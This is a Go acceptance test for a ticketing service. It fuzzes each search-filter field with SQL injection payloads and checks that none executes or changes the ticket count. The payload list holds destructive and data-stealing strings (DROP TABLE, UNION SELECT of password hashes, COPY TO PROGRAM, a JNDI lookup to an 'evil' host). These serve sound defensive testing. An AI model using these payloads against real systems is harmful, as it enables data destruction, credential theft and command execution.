package tickets

import (
	"testing"

	"github.com/shaneburrell/quikticket/internal/repo"
)

// Day 11 acceptance: SQL injection fuzz over the filter DSL. Every string the
// filter accepts is a bind parameter (house rule: no SQL interpolation), and
// full-text goes through websearch_to_tsquery, which survives junk lexemes.
// This test throws the classic payload shelf at every text-bearing filter and
// demands the same outcome each time: a clean result or a clean rejection,
// never an executed statement. The final check — ticket count unchanged and
// everything still queryable — is what "DROP TABLE never landed" means here.
func TestSearchFilterDSLIsInjectionProof(t *testing.T) {
	e := newEnv(t)
	ctx := e.as("admin")

	base, err := e.svc.Search(ctx, repo.TicketFilter{Limit: 100})
	if err != nil {
		t.Fatal(err)
	}
	baseN := len(base.Items)
	if baseN == 0 {
		e.create(ctx, CreateInput{Type: "incident", Title: "baseline row"})
		base, _ = e.svc.Search(ctx, repo.TicketFilter{Limit: 100})
		baseN = len(base.Items)
	}

	injections := []string{
		"'; DROP TABLE tickets; --",
		"' OR '1'='1",
		"' UNION SELECT password_hash FROM users --",
		"1); DELETE FROM ticket_comments; --",
		"$$; UPDATE tickets SET priority='critical'; $$",
		"admin'--",
		"' || pg_sleep(0.1) || '",
		"\\'; TRUNCATE tenants; --",
		"%${jndi:ldap://evil}",
		"'; COPY tickets TO PROGRAM 'id'; --",
	}
	// Each knob the DSL exposes for free text gets each payload. A filter may
	// legitimately reject nonsense (e.g. a non-uuid assignee); what it must
	// never do is execute the payload or panic.
	knobs := []string{"text", "tags", "statuses", "priorities", "types", "urgencies", "queue", "group", "assignee", "requester"}
	for _, inj := range injections {
		for _, name := range knobs {
			f := repo.TicketFilter{Limit: 10}
			switch name {
			case "text":
				f.Text = inj
			case "tags":
				f.Tags = []string{inj}
			case "statuses":
				f.Statuses = []string{inj}
			case "priorities":
				f.Priorities = []string{inj}
			case "types":
				f.Types = []string{inj}
			case "urgencies":
				f.Urgencies = []string{inj}
			case "queue":
				f.Queue = inj
			case "group":
				f.Group = inj
			case "assignee":
				f.AssigneeID = inj
			case "requester":
				f.RequesterID = inj
			}
			res, err := e.svc.Search(ctx, f)
			if err != nil {
				continue // clean rejection of a nonsense filter is fine
			}
			if len(res.Items) > 0 {
				t.Errorf("payload %q in %s matched %d tickets — filter semantics drifted", inj, name, len(res.Items))
			}
		}
	}

	after, err := e.svc.Search(ctx, repo.TicketFilter{Limit: 100})
	if err != nil {
		t.Fatalf("search after fuzz run: %v", err)
	}
	if len(after.Items) != baseN {
		t.Errorf("ticket count changed from %d to %d during fuzz run", baseN, len(after.Items))
	}
}
